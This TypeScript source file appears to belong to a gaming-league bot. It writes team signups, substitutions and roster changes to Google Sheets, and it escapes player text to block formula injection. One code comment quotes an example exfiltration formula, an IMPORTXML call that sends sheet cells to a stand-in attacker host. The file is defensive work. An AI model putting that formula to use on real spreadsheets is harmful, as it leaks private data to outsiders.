import { SheetsClient } from "../google/sheets-client";
import {
  ApplicationQuestionType,
  leagueApplicationSheetCells,
} from "../models/league-application";
import { SheetHelper } from "../utility/sheet-helper";
import { DB } from "../db/db";
import {
  LeaguePlayer,
  PlayerRank,
  Platform,
  SheetsPlayer,
  VesaDivision,
} from "../models/league-models";
import {
  LeagueDataRepository,
  RosterChangeData,
  SignupData,
  SignupResult,
  SubRequestData,
  WriteResult,
} from "./league-data.repository";

/**
 * Rows are appended with valueInputOption=USER_ENTERED, so Sheets parses each
 * cell as if someone typed it. A free-text value starting with = + - @ (or a
 * tab/CR) would run as a formula, e.g. `=IMPORTXML("https://attacker/?"&A1:Z50,"//x")`
 * leaks sheet contents when an admin opens it. A leading ' makes Sheets store
 * the cell as plain text; the ' isn't displayed and isn't returned on read.
 */
export const sheetText = (s: string): string =>
  /^[=+\-@\t\r]/.test(s) ? `'${s}` : s;

/**
 * Free-text application answers are always stored as plain text: with
 * USER_ENTERED, Sheets would turn short answers like "1-2" or "5/11" into
 * dates or numbers. The leading ' isn't displayed. Empty answers stay empty.
 *
 * Choice and multi answers are option labels from the form, not player
 * text, so they're written as is (still formula-guarded by sheetText). A
 * forced-text cell fails the sheet's own data validation on those columns.
 */
const sheetAnswer = (s: string, type: ApplicationQuestionType): string =>
  type === "text" ? (s === "" ? s : `'${s}`) : sheetText(s);

export class LeagueSheetRepository implements LeagueDataRepository {
  /**
   * @param sheets e.g. `new GoogleSheetsClient(serviceAccountKeyJson)`; the
   *   caller supplies credentials, so this works without a key file on disk.
   */
  constructor(
    private db: DB,
    private sheets: SheetsClient,
  ) {}

  async writeSignup(data: SignupData): Promise<SignupResult | null> {
    const {
      teamName,
      teamNoDays,
      teamCompKnowledge,
      player1,
      player2,
      player3,
      additionalComments,
    } = data;

    const activeSeason = await this.db.getActiveLeagueSeason();
    if (!activeSeason) {
      throw new Error("No season found with active signups.");
    }
    const returningPlayersCount = [player1, player2, player3].reduce(
      (count, player) => {
        if (player.previous_season_vesa_division !== VesaDivision.None) {
          return count + 1;
        } else {
          return count;
        }
      },
      0,
    );

    const values = [
      [
        new Date().toISOString(),
        sheetText(teamName),
        sheetText(teamNoDays),
        sheetText(teamCompKnowledge),
        `${returningPlayersCount} returning players`,
        ...this.convertSheetsPlayer(player1),
        ...this.convertSheetsPlayer(player2),
        ...this.convertSheetsPlayer(player3),
        sheetText(additionalComments),
        ...(data.application
          ? leagueApplicationSheetCells(
              data.application.form.questions,
              data.application.answers,
            ).map((cell, i) =>
              sheetAnswer(cell, data.application!.form.questions[i].type),
            )
          : []),
      ],
    ];

    const signupRange = this.toSheetRange(activeSeason.signupSheet);
    const response = await this.sheets.appendRow(
      signupRange.id,
      signupRange.range,
      values[0],
    );
    const rowNumber = SheetHelper.GET_ROW_NUMBER_FROM_UPDATE_RESPONSE(response);

    if (rowNumber === null) {
      return null;
    }

    return {
      rowNumber: rowNumber - SheetHelper.STARTING_CELL_OFFSET,
      seasonInfo: {
        signupPrioEndDate: activeSeason.signupPrioEndDate,
        startDate: activeSeason.startDate,
      },
    };
  }

  async writeSubRequest(data: SubRequestData): Promise<WriteResult> {
    const {
      teamDivision,
      teamName,
      weekNumber,
      playerOut,
      playerIn,
      playerInDivision,
      commandUser,
      additionalComments,
    } = data;

    const activeSeason = await this.db.getActiveLeagueSeason();
    if (!activeSeason) {
      throw new Error("No season found with active signups.");
    }
    const values = [
      [
        new Date().toISOString(),
        teamDivision,
        sheetText(teamName),
        weekNumber,
        ...this.convertSubRequestPlayer(playerOut),
        ...this.convertSubRequestPlayer(playerIn),
        playerInDivision,
        sheetText(additionalComments),
        sheetText(`${commandUser.displayName} (${commandUser.id})`),
      ],
    ];

    // tab name is derived from the division rather than subSheet.tabName, which is a single static value
    const tabName = `DIV ${teamDivision.replace("Division", "")} Log`;
    const response = await this.sheets.appendRow(
      activeSeason.subSheet.spreadsheetId,
      `${tabName}!${activeSeason.subSheet.rangeStart}`,
      values[0],
    );
    const rowNumber = SheetHelper.GET_ROW_NUMBER_FROM_UPDATE_RESPONSE(response);

    return {
      rowNumber: rowNumber ?? null,
      url: `https://docs.google.com/spreadsheets/d/${activeSeason.subSheet.spreadsheetId}`,
      tabName,
    };
  }

  async writeRosterChange(data: RosterChangeData): Promise<WriteResult> {
    const {
      teamDivision,
      teamName,
      playerOut,
      playerIn,
      commandUser,
      additionalComments,
    } = data;

    const activeSeason = await this.db.getActiveLeagueSeason();
    if (!activeSeason) {
      throw new Error("No season found with active signups.");
    }
    const values = [
      [
        new Date().toISOString(),
        teamDivision,
        sheetText(teamName),
        ...this.convertSubRequestPlayer(playerOut),
        ...this.convertSubRequestPlayer(playerIn),
        sheetText(additionalComments),
        sheetText(`${commandUser.displayName} (${commandUser.id})`),
      ],
    ];

    const rosterChangeRange = this.toSheetRange(activeSeason.rosterChangeSheet);
    const response = await this.sheets.appendRow(
      rosterChangeRange.id,
      rosterChangeRange.range,
      values[0],
    );
    const rowNumber = SheetHelper.GET_ROW_NUMBER_FROM_UPDATE_RESPONSE(response);

    return {
      rowNumber: rowNumber ?? null,
      url: `https://docs.google.com/spreadsheets/d/${activeSeason.rosterChangeSheet.spreadsheetId}`,
      tabName: activeSeason.rosterChangeSheet.tabName,
    };
  }

  async getRosterDiscordIds(): Promise<Map<string, string>> {
    const activeSeason = await this.db.getActiveLeagueSeason();
    if (!activeSeason?.rosterSheet) {
      return new Map();
    }

    const { spreadsheetId } = activeSeason.rosterSheet;
    const divTabs = (await this.sheets.getSheetTitles(spreadsheetId)).filter(
      (title) => /^DIV \d+$/.test(title),
    );

    const rosterMap = new Map<string, string>();

    for (const tab of divTabs) {
      const rows = await this.sheets.getValues(spreadsheetId, `${tab}!A2:J`);

      for (const row of rows) {
        const teamName = row[0];
        if (!teamName) continue;
        const p1Id = row[3];
        const p2Id = row[6];
        const p3Id = row[9];
        if (p1Id) rosterMap.set(p1Id, teamName);
        if (p2Id) rosterMap.set(p2Id, teamName);
        if (p3Id) rosterMap.set(p3Id, teamName);
      }
    }

    return rosterMap;
  }

  private toSheetRange(sheet: {
    spreadsheetId: string;
    tabName: string;
    rangeStart: string;
  }): { id: string; range: string } {
    return {
      id: sheet.spreadsheetId,
      range: `${sheet.tabName}!${sheet.rangeStart}`,
    };
  }

  private convertSheetsPlayer(player: SheetsPlayer): (string | number)[] {
    return [
      sheetText(player.name),
      player.discordId,
      sheetText(player.overstatLink ?? "No overstat"),
      VesaDivision[player.previous_season_vesa_division],
      sheetText(player.previous_season_team_name?.trim() || "None entered"),
      PlayerRank[player.rank],
      Platform[player.platform],
      player.elo ?? "No elo on record",
    ];
  }

  private convertSubRequestPlayer(player: LeaguePlayer): (string | number)[] {
    return [
      sheetText(`${player.name} (${player.discordId})`),
      sheetText(player.overstatLink ?? "No overstat"),
    ];
  }
}
